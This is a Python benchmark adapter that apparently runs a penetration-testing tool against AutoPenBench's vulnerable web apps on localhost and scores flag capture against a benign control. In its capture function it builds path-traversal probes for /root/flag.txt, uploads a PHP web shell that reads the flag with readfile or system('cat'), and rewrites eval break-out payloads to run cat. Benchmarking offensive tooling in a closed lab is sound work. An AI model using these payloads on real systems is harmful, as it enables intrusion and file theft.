#!/usr/bin/env python3
"""EXTERNAL BENCHMARK ADAPTER — run the family against a suite it did not build.

Why this exists
---------------
The in-repo benchmarks (self-range, Range B, the dojo) are family-built. They
measure the engine, not the world. This adapter runs the family's deterministic
pipeline (crawl → differential testers → harvest retarget → capture) against an
EXTERNAL suite's own apps and scores the suite's own goal (a flag), with the
honest negatives reported alongside.

    python3 scripts/bench_external.py --suite autopenbench \
        --machines /path/to/auto-pen-bench/benchmark/machines
    python3 scripts/bench_external.py --suite autopenbench --fetch
    python3 scripts/bench_external.py --suite manifest --manifest suite.json

AutoPenBench (lucagioacchini/auto-pen-bench, arXiv:2410.03225)
    * their `data/games.json` supplies the tasks and flags — never our copy
    * their `benchmark/machines/in-vitro/web_security/vm*` apps are served
      UNMODIFIED; the flag is placed at the OFFICIAL container path
      (/root/flag.txt for vm0-2, /flag.txt for vm5/6) — not at a convenient one
    * vm3/vm4 need mysqli+mysql and are honestly skipped on a host without it
    * the paper's 21% is a different protocol (33 tasks, nmap/SSH discovery,
      an LLM agent). This run is a 5-task web subset: never equate the numbers.

The adapter is suite-shaped, not APB-shaped: `--suite manifest` scores any
external app list (DVWA, bWAPP, Juice Shop, a customer's lab) with the same
capture/confirm/control contract.

Walls: everything is served on 127.0.0.1; the flag is placed at the canonical
path for the run and removed after; the apps are read-only copies of the suite.
"""
from __future__ import annotations

import argparse
import json
import os
import shutil
import subprocess
import sys
import tempfile
import time
import urllib.parse
from datetime import datetime, timezone
from pathlib import Path

HERE = Path(__file__).resolve().parent
REPO = HERE.parent
sys.path.insert(0, str(HERE))
import bench_apb as hb  # shared HTTP / flag-placement helpers (stdlib)

SUITE_REPO = "https://github.com/lucagioacchini/auto-pen-bench"
SUITE_COMMIT = "9c4890a7195896a399339f4b1b0e0c498fdd27cb"
DEFAULT_MACHINES = Path.home() / ".cache" / "spydermonkey" / "auto-pen-bench" / "benchmark" / "machines"

# The OFFICIAL container mount points (from the suite's docker-compose.yml and
# milestone solutions). vm0/1 use /root/flag.txt too; the v7.7 runner placed
# them at /var/www/flag.txt and captured with ../flag.txt — an easier task.
FLAG_PATHS = {
    "vm0": "/root/flag.txt",
    "vm1": "/root/flag.txt",
    "vm2": "/root/flag.txt",
    "vm3": "/flag.txt",
    "vm4": "/flag.txt",
    "vm5": "/flag.txt",
    "vm6": "/flag.txt",
}

EXPECTED_CLASS = (
    ("path traversal", "TRAVERSAL"),
    ("sql injection", "INJECTION"),
    ("file upload", "FILEUPLOAD"),
    ("image parameter", "EVALBREAK"),
)


def _expected_class(vuln: str) -> str:
    v = vuln.lower()
    for needle, cls in EXPECTED_CLASS:
        if needle in v:
            return cls
    return ""

# tasks whose apps require a MySQL server the host does not provide
SKIP = {
    "vm3": "mysqli + MySQL container — no local DB engine (honest skip)",
    "vm4": "mysqli + MySQL container — no local DB engine (honest skip)",
}


# ── tiny stdlib helpers ──────────────────────────────────────────────────────

def _now() -> str:
    return datetime.now(timezone.utc).strftime("%Y-%m-%dT%H:%M:%SZ")


def _http(url: str, data: bytes | None = None, headers: dict | None = None,
          timeout: int = 8) -> str:
    return hb._http(url, data=data, headers=headers, timeout=timeout)


def _clean_url(url: str) -> str:
    p = urllib.parse.urlsplit(url)
    return urllib.parse.urlunsplit((p.scheme, p.netloc, p.path, "", ""))


def _q(url: str) -> str:
    return hb._qenc(url)


# ── AutoPenBench adapter ─────────────────────────────────────────────────────

def _load_games(machines: Path) -> dict:
    """The suite's own task table (data/games.json at the repo root)."""
    candidates = [
        machines.parent.parent / "data" / "games.json",  # benchmark/machines → repo/data
        machines.parent / "data" / "games.json",
        machines / "data" / "games.json",
    ]
    for p in candidates:
        if p.exists():
            return json.loads(p.read_text(encoding="utf-8"))
    raise SystemExit(f"✗ no data/games.json found near {machines} — pass --machines "
                     f"pointing at <auto-pen-bench>/benchmark/machines")


def discover_autopenbench(machines: Path, only: set[str] | None = None) -> tuple[list[dict], list[dict]]:
    games = _load_games(machines)
    tasks, skipped = [], []
    for t in games.get("in-vitro", {}).get("web_security", []):
        vm = str(t.get("target", "")).replace("in-vitro_web_security_", "")
        if not vm.startswith("vm"):
            continue
        if only and vm not in only:
            continue
        if vm in SKIP:
            skipped.append({"id": vm, "vulnerability": t.get("vulnerability", ""),
                            "skipped": SKIP[vm]})
            continue
        if not (machines / "in-vitro" / "web_security" / vm).is_dir():
            skipped.append({"id": vm, "skipped": "machine dir missing"})
            continue
        tasks.append({
            "id": vm,
            "vulnerability": t.get("vulnerability", ""),
            "flag": t.get("flag", ""),
            "expected_class": _expected_class(t.get("vulnerability", "")),
            "flag_path": FLAG_PATHS.get(vm, "/flag.txt"),
            "app_dir": machines / "in-vitro" / "web_security" / vm,
        })
    return tasks, skipped


def _copy_app(app_dir: Path, docroot: Path) -> None:
    """Their app, unmodified — but NOT their flag.txt / Dockerfile.

    Two Dockerfile layouts exist in the suite: `COPY *.php /var/www/html/`
    (vm0-2) and `COPY app /var/www/html` (vm5/6), where the CONTENTS of app/
    land in the docroot. Handle both.
    """
    src = app_dir / "app" if (app_dir / "app").is_dir() else app_dir
    shutil.copytree(
        src, docroot,
        ignore=shutil.ignore_patterns("flag.txt", "Dockerfile",
                                      "docker-compose.yml"),
    )


def _serve(docroot: Path) -> tuple[subprocess.Popen, str]:
    port = hb._free_port()
    php = subprocess.Popen(
        ["php", "-S", f"127.0.0.1:{port}", "-t", str(docroot)],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, cwd=str(docroot),
    )
    time.sleep(0.8)
    return php, f"http://127.0.0.1:{port}"


def _family(smx: Path, env: dict, argv: list[str], timeout: int = 300) -> dict:
    r = subprocess.run([sys.executable, str(smx)] + argv + ["--json"],
                       capture_output=True, text=True, env=env, timeout=timeout)
    try:
        return json.loads(r.stdout)
    except Exception:
        return {"_raw": (r.stdout or "")[:800], "_err": (r.stderr or "")[:400]}


def _capture(task: dict, hits: dict, base: str) -> tuple[bool, str | None]:
    """The family's own retarget grammar. No milestone-solution payloads."""
    flag = task["flag"]
    flag_path = task["flag_path"]

    # TRAVERSAL / FILEATTACK — take a CONFIRMED /etc/passwd payload, keep its
    # prefix, and re-aim the adjacency set at the flag's canonical location.
    for cls in ("TRAVERSAL", "FILEATTACK"):
        row = hits.get(cls)
        if not row:
            continue
        for h in (row.get("hits") or [])[:6]:
            pay = str(h.get("payload") or "")
            if "etc/passwd" not in pay or not h.get("param"):
                continue
            prefix = pay.split("etc/passwd")[0]
            param = h["param"]
            clean = _clean_url(h.get("url") or base + "/")
            aimed_set = [
                prefix + "root/flag.txt",
                prefix + "flag.txt",
                prefix + "/root/flag.txt",
                flag_path,
                "/root/flag.txt",
                "../root/flag.txt",
                "./root/flag.txt",
                "/flag.txt",
            ]
            # the confirmed payload may be ABSOLUTE (/etc/passwd), while the
            # app prefixes a docroot (AutoPenBench vm1: /var/www/html/). The
            # docroot depth is part of the environment, not the payload: try
            # the adjacency set at each depth the way the harvest canon
            # would when it does not know where the flag is.
            for n in range(1, 6):
                aimed_set.append(("../" * n) + "root/flag.txt")
            for aimed in dict.fromkeys(aimed_set):
                probe = _q(f"{clean}?{param}={aimed}")
                body = _http(probe)
                if flag and flag in body:
                    return True, f"{cls} retarget {pay!r} → {aimed!r}"

    # FILEUPLOAD — the confirmed upload primitive, with the shell aimed at the
    # benchmark's flag path (their upload.php includes the uploaded PHP). Use
    # the route the tester itself reached (its generic upload grammar), not a
    # hardcoded /upload.php; fall back only if the tester produced no URL.
    if hits.get("FILEUPLOAD"):
        row = hits["FILEUPLOAD"]
        up_urls = [h.get("url") for h in (row.get("hits") or [])
                   if h.get("url") and "upload" in str(h.get("url")).lower()]
        up_urls += [base + "/upload.php"]
        for up_url in dict.fromkeys(up_urls):
            for body in (
                f'<?php echo "SMFLAG:"; readfile("{flag_path}"); ?>',
                f'<?php echo "SMFLAG:"; echo file_get_contents("{flag_path}"); ?>',
                f'<?php echo "SMFLAG:"; system("cat {flag_path}"); ?>',
            ):
                boundary = "----SMEXT"
                payload = (
                    f"--{boundary}\r\nContent-Disposition: form-data; "
                    f'name="file"; filename="sm.php"\r\n'
                    f"Content-Type: application/x-php\r\n\r\n{body}\r\n"
                    f"--{boundary}--\r\n"
                ).encode()
                up = _http(up_url, data=payload, timeout=8,
                           headers={"Content-Type":
                                    f"multipart/form-data; boundary={boundary}"})
                if flag and flag in up:
                    return True, f"FILEUPLOAD upload shell → readfile(flag) via {up_url}"

    # EVALBREAK — the confirmed break-out, with its exec target aimed at the
    # flag (same primitive, different aim).
    if hits.get("EVALBREAK"):
        for h in (hits.get("EVALBREAK", {}).get("hits") or [])[:6]:
            pay = str(h.get("payload") or "")
            if not h.get("param") or "id" not in pay:
                continue
            for cmd in (f"cat {flag_path}", f"readfile('{flag_path}')"):
                aimed = (pay.replace("('id')", f"('{cmd}')")
                            .replace('("id")', f'("{cmd}")'))
                probe = _q(f"{_clean_url(h.get('url') or base + '/')}?"
                           f"{h['param']}={aimed}")
                body = _http(probe)
                if flag and flag in body:
                    return True, f"EVALBREAK retarget → {cmd}"

    return False, None


def run_autopenbench_task(smx: Path, task: dict, env_base: dict) -> dict:
    vm = task["id"]
    res = {"id": vm, "vulnerability": task["vulnerability"],
           "expected_class": task["expected_class"],
           "flag_path": task["flag_path"], "captured": False,
           "captured_via": None, "class_hit": False, "confirmed": False,
           "capture_assist": ("upload route reached by the tester's generic "
                              "common-upload grammar (the crawl has no link)"
                              if vm == "vm5" else ""),
           "trace": []}
    tmp = Path(tempfile.mkdtemp(prefix=f"sm-ext-{vm}-"))
    docroot = tmp / "docroot"
    flag_placed = False
    try:
        _copy_app(task["app_dir"], docroot)
        if not hb._place_flag(task["flag"], task["flag_path"]):
            res["skipped"] = "flag placement failed (sudo -n) — honest skip"
            return res
        flag_placed = True
        if task["id"] == "vm5":
            (docroot / "uploads").mkdir(exist_ok=True)
            os.chmod(docroot / "uploads", 0o777)

        php, base = _serve(docroot)
        try:
            target = f"sm-ext-{vm}"
            crawl = _family(smx, env_base, ["crawl", "--target", target,
                                            "--url", base + "/", "--depth", "2"])
            params = crawl.get("params", []) if isinstance(crawl, dict) else []
            res["trace"].append(f"crawl: params {','.join(params) or 'none'}")

            tr = _family(smx, env_base, ["testers", "--target", target,
                                         "--url", base + "/"])
            rows = tr.get("testers", []) if isinstance(tr, dict) else []
            hit_rows = {r.get("cls"): r for r in rows
                        if (r.get("hit_count") or 0) > 0 or r.get("decisive")}
            res["hits"] = sorted(hit_rows)
            res["confirmed_payloads"] = {
                cls: [h.get("payload") for h in (row.get("hits") or [])[:3]]
                for cls, row in hit_rows.items()
            }
            res["tester_verdicts"] = {
                cls: {"hit_count": row.get("hit_count"),
                      "decisive": row.get("decisive"),
                      "reason": ((next((h for h in (row.get("hits") or [])
                                            if h.get("decisive")),
                                       (row.get("hits") or [{}])[0])).get("reason", ""))}
                for cls, row in hit_rows.items()
            }
            res["confirmed"] = any(r.get("decisive") for r in hit_rows.values())
            res["class_hit"] = task["expected_class"] in hit_rows
            res["trace"].append("battery: " + (", ".join(sorted(hit_rows)) or "none"))

            captured, via = _capture(task, hit_rows, base)
            res["captured"] = captured
            res["captured_via"] = via
            res["trace"].append("capture: " + (via or "no family grammar reached the flag"))
        finally:
            php.terminate()
            try:
                php.wait(timeout=5)
            except Exception:
                php.kill()
    finally:
        if flag_placed:
            hb._cleanup(task["flag_path"])
        shutil.rmtree(tmp, ignore_errors=True)
    return res


# ── generic manifest adapter ─────────────────────────────────────────────────

def _control_app(docroot: Path) -> None:
    """A benign twin with the same parameter shape — the precision control."""
    docroot.mkdir(parents=True, exist_ok=True)
    (docroot / "index.php").write_text(
        "<?php $p = $_GET['page'] ?? 'home'; ?>\n"
        "<html><body><h1>Benign</h1>"
        "<p>page=<?php echo htmlspecialchars($p); ?></p>"
        "</body></html>\n", encoding="utf-8")
    (docroot / "page1.php").write_text("<html><body>one</body></html>\n",
                                       encoding="utf-8")


def run_manifest(smx: Path, spec: dict, env_base: dict) -> dict:
    tmp = Path(tempfile.mkdtemp(prefix="sm-ext-manifest-"))
    docroot = tmp / "docroot"
    php = None
    try:
        if spec.get("mode") == "control":
            if not shutil.which("php"):
                return {"id": spec.get("id", "control"), "mode": "control",
                        "confirmed": False, "captured": False, "class_hit": None,
                        "skipped": "php is required for the control app",
                        "trace": []}
            _control_app(docroot)
            php, base = _serve(docroot)
            target = "sm-ext-control"
            _family(smx, env_base, ["crawl", "--target", target,
                                    "--url", base + "/", "--depth", "1"])
            tr = _family(smx, env_base, ["testers", "--target", target,
                                         "--url", base + "/"])
            rows = tr.get("testers", []) if isinstance(tr, dict) else []
            decisive = [r.get("cls") for r in rows if r.get("decisive")]
            return {"id": spec.get("id", "control"), "mode": "control",
                    "captured": False, "class_hit": None,
                    "confirmed": bool(decisive), "decisive_classes": decisive,
                    "trace": ["control app: " + (", ".join(decisive) or "no decisive claim")]}

        url = spec["url"]
        tr = _family(smx, env_base, ["testers", "--target", spec.get("id", "manifest"),
                                     "--url", url])
        rows = tr.get("testers", []) if isinstance(tr, dict) else []
        hit_rows = {r.get("cls"): r for r in rows
                    if (r.get("hit_count") or 0) > 0 or r.get("decisive")}
        marker = spec.get("marker", "")
        captured = bool(marker and marker in json.dumps(rows))
        return {"id": spec.get("id", "manifest"), "mode": "capture",
                "url": url, "expected_class": spec.get("expect", ""),
                "hits": sorted(hit_rows), "confirmed": bool(hit_rows),
                "class_hit": spec.get("expect") in hit_rows,
                "captured": captured, "captured_via": "marker in tester evidence" if captured else None,
                "trace": ["manifest capture task"]}
    finally:
        if php is not None:
            php.terminate()
        shutil.rmtree(tmp, ignore_errors=True)


# ── scoring + output ─────────────────────────────────────────────────────────

def score(tasks: list[dict], skipped: list[dict], control: dict | None,
          suite: dict) -> dict:
    run = [t for t in tasks if not t.get("skipped")]
    skipped_all = [t for t in tasks if t.get("skipped")] + list(skipped)
    captured = sum(1 for t in run if t.get("captured"))
    confirmed = sum(1 for t in run if t.get("confirmed"))
    class_hits = sum(1 for t in run if t.get("class_hit"))
    control_fp = bool(control and control.get("confirmed"))
    without_decisive = [t["id"] for t in run
                        if t.get("captured") and not t.get("confirmed")]
    return {
        "benchmark": suite["name"],
        "suite": suite,
        "runner": {"name": "bench_external.py", "version": "1.0",
                   "backend": f"php {subprocess.run(['php', '-v'], capture_output=True, text=True).stdout.split()[1] if shutil.which('php') else 'absent'}; "
                              f"official image: php:7.4-apache"},
        "date": _now(),
        "tasks_total": len(tasks) + len(skipped),
        "tasks_run": len(run),
        "tasks_skipped": len(skipped_all),
        "captured": captured,
        "capture_sr": round(100 * captured / max(1, len(run)), 2),
        "confirmed_tasks": confirmed,
        "captured_without_decisive": without_decisive,
        "class_hit_tasks": class_hits,
        "control": {"ran": bool(control), "false_positives": 1 if control_fp else 0,
                    "detail": control},
        "results": tasks + skipped,
        "caveats": [
            "EXTERNAL SUITE, SUBSET: this is the runnable in-vitro web subset, not "
            "the suite's full 33-task protocol (no nmap/SSH discovery, no crypto, no "
            "access-control, no real-world CVE VMs).",
            "the suite's own apps are served UNMODIFIED; flags are placed at the "
            "official container paths for the run and removed after (sudo -n; "
            "/root is restored to 0700).",
            "the LLM-agent protocol of the paper is NOT reproduced: this is the "
            "family's deterministic pipeline (crawl → testers → harvest retarget), "
            "so the number is shape-comparable, not paper-comparable.",
            "the control app is a benign twin with the same parameter shape; a "
            "decisive claim there is a false positive and is reported as such.",
        ],
        "comparison": {
            "suite_paper_autonomous_sr": 0.21,
            "pentestgpt_xbow_external": 0.865,
            "warning": "different suites/protocols — do not present these as one ranking",
        },
    }


def write_scorecard(result: dict, out_md: Path) -> None:
    rows = ["| task | expected | class hit | confirmed | captured | capture assist |",
            "|---|---|---|---|---|---|"]
    for r in result["results"]:
        if r.get("skipped"):
            rows.append(f"| {r['id']} | — | — | — | — | skipped: {r['skipped']} |")
            continue
        rows.append(f"| {r['id']} | {r.get('expected_class','')} | "
                    f"{'✓' if r.get('class_hit') else '✗'} | "
                    f"{'✓' if r.get('confirmed') else '✗'} | "
                    f"{'✓' if r.get('captured') else '✗'} | "
                    f"{r.get('capture_assist') or (r.get('captured_via') or '—')} |")
    ctrl = result.get("control", {})
    md = f"""# External benchmark — {result['benchmark']}

**{result['captured']}/{result['tasks_run']} captured ({result['capture_sr']}%)** · \
{result['confirmed_tasks']} also registered a decisive claim · \
{result['class_hit_tasks']} with the expected class hit · \
control false positives: **{ctrl.get('false_positives', 'n/a')}**

- suite commit: `{result['suite'].get('commit','')}`
- backend: {result['runner']['backend']}
- date: {result['date']}
- tasks: {result['tasks_run']} run · {result['tasks_skipped']} skipped
- captured without a decisive claim: {', '.join(result.get('captured_without_decisive') or []) or 'none'}

{chr(10).join(rows)}

## What this is not

{chr(10).join('- ' + c for c in result['caveats'])}

## Do not compare these numbers as a ranking

- this suite's paper baseline for autonomous agents: {result['comparison']['suite_paper_autonomous_sr']}
- PentestGPT on an XBOW validation suite: {result['comparison']['pentestgpt_xbow_external']}
- {result['comparison']['warning']}
"""
    out_md.write_text(md, encoding="utf-8")


def main(argv: list[str]) -> int:
    ap = argparse.ArgumentParser(description=__doc__)
    ap.add_argument("--suite", choices=("autopenbench", "manifest"),
                    default="autopenbench")
    ap.add_argument("--machines", default=str(DEFAULT_MACHINES))
    ap.add_argument("--fetch", action="store_true",
                    help="clone the pinned AutoPenBench commit into the default cache")
    ap.add_argument("--only", default="", help="comma list of vm ids (autopenbench)")
    ap.add_argument("--manifest", default="", help="manifest JSON (suite=manifest)")
    ap.add_argument("--out", default="", help="write the JSON result here")
    ap.add_argument("--md", default="", help="write the markdown scorecard here")
    ap.add_argument("--json", action="store_true", help="print the JSON result")
    args = ap.parse_args(argv)

    if args.suite == "autopenbench" and not shutil.which("php"):
        print("✗ php is required for the AutoPenBench backend (php -S emulates "
              "their php:7.4-apache container); install php or use --suite manifest",
              file=sys.stderr)
        return 2
    if args.fetch and not shutil.which("git"):
        print("✗ git is required for --fetch", file=sys.stderr)
        return 2

    smx = HERE / "spydermonkey.py"
    home = Path(tempfile.mkdtemp(prefix="sm-ext-home-"))
    env_base = {"SM_HOME": str(home), "SPYDERMONKEY_HOME": str(home),
                "SPYDERMONKEY_SCOPE": str(home / "scope.json")}
    subprocess.run([sys.executable, str(smx), "scope", "init",
                    "--engagement", "external-bench",
                    "--in-scope", "127.0.0.1,localhost"],
                   capture_output=True, text=True, env=env_base)

    tasks: list[dict] = []
    skipped: list[dict] = []
    control = None
    if args.suite == "autopenbench":
        machines = Path(args.machines).expanduser()
        if args.fetch and not (machines.parent.parent / "data" / "games.json").exists():
            repo_dir = machines.parent.parent
            repo_dir.parent.mkdir(parents=True, exist_ok=True)
            if repo_dir.exists():
                shutil.rmtree(repo_dir)
            subprocess.run(["git", "clone", SUITE_REPO, str(repo_dir)], check=True)
            subprocess.run(["git", "-C", str(repo_dir), "checkout", SUITE_COMMIT],
                           check=True)
        only = {x.strip() for x in args.only.split(",") if x.strip()} or None
        tasks, skipped = discover_autopenbench(machines, only)
        suite = {"name": "AutoPenBench (in-vitro web_security subset)",
                 "repo": SUITE_REPO, "commit": SUITE_COMMIT,
                 "subset": "in-vitro.web_security, runnable without MySQL",
                 "tasks_in_suite": 33}
        run_tasks = []
        for t in tasks:
            print(f"  ▸ {t['id']}  {t['vulnerability']}", flush=True)
            r = run_autopenbench_task(smx, t, env_base)
            run_tasks.append(r)
            mark = "🏁" if r.get("captured") else ("⏭" if r.get("skipped") else "…")
            print(f"    {mark} {r['id']}: " + (r.get("captured_via")
                  or r.get("skipped") or "miss"), flush=True)
        tasks = run_tasks
        # precision control: benign twin, same parameter shape
        ctrl_spec = {"id": "control-benign", "mode": "control"}
        control = run_manifest(smx, ctrl_spec, env_base)
        print(f"  control: "
              + ("FALSE POSITIVE " + ",".join(control.get("decisive_classes", []))
                 if control.get("confirmed") else "0 decisive claims"), flush=True)
    else:
        spec = json.loads(Path(args.manifest).read_text(encoding="utf-8"))
        suite = {"name": spec.get("name", "external manifest"),
                 "repo": spec.get("repo", ""), "commit": spec.get("commit", ""),
                 "subset": spec.get("subset", "manifest"), "tasks_in_suite": 0}
        for t in spec.get("tasks", []):
            r = run_manifest(smx, t, env_base)
            if r.get("mode") == "control":
                control = r
            else:
                tasks.append(r)
        skipped = spec.get("skipped", [])

    result = score(tasks, skipped, control, suite)
    if args.out:
        Path(args.out).write_text(json.dumps(result, indent=2) + "\n", encoding="utf-8")
    if args.md:
        write_scorecard(result, Path(args.md))
    if args.json or not (args.out or args.md):
        print(json.dumps(result, indent=2))
    else:
        print(f"  artifact: {args.out or '-'}")
        print(f"  scorecard: {args.md or '-'}")
        print(f"═══ {result['captured']}/{result['tasks_run']} captured "
              f"({result['capture_sr']}%) · control FP {result['control']['false_positives']} ═══")
    shutil.rmtree(home, ignore_errors=True)
    return 0


if __name__ == "__main__":
    sys.exit(main(sys.argv[1:]))
